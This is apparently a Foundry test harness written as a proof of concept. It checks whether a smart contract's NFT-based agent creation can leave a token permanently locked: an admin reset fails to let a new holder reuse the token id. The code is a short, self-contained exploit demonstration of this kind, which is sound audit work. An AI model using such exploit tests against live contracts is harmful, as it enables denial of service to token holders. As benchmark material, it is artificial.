// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L05_r1 is ExhibitHarness {
    MockERC721 nft;
    address alice = address(0xA11CE);
    address bob = address(0xB0B);
    uint256 constant TOKEN_ID = 123;

    function exploit() internal override {
        _impact("token_decimals", 18);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(alice, TOKEN_ID);

        // Alice creates agent with NFT 123
        bytes32 pid1 = keccak256("pid1");
        vm.prank(alice);
        blueprint.createAgentWithNFT(pid1, "proposal", address(0), "server", TOKEN_ID);

        // Simulate transfer: mint NFT 123 to Bob
        nft.mint(bob, TOKEN_ID);

        // Bob tries to create agent with same NFT -> should revert
        bytes32 pid2 = keccak256("pid2");
        vm.prank(bob);
        vm.expectRevert("NFT token id already used");
        blueprint.createAgentWithNFT(pid2, "proposal", address(0), "server", TOKEN_ID);

        // Admin resets the blocked token for Bob
        blueprint.resetAgentCreationStatus(bob, TOKEN_ID);

        // Assert harmful outcome (permanent lock): Bob's retry should still revert.
        // If reset works, Bob succeeds and this expectRevert fails -> test fails -> no vulnerability.
        bytes32 pid3 = keccak256("pid3");
        vm.prank(bob);
        vm.expectRevert("NFT token id already used");
        blueprint.createAgentWithNFT(pid3, "proposal", address(0), "server", TOKEN_ID);
    }
}
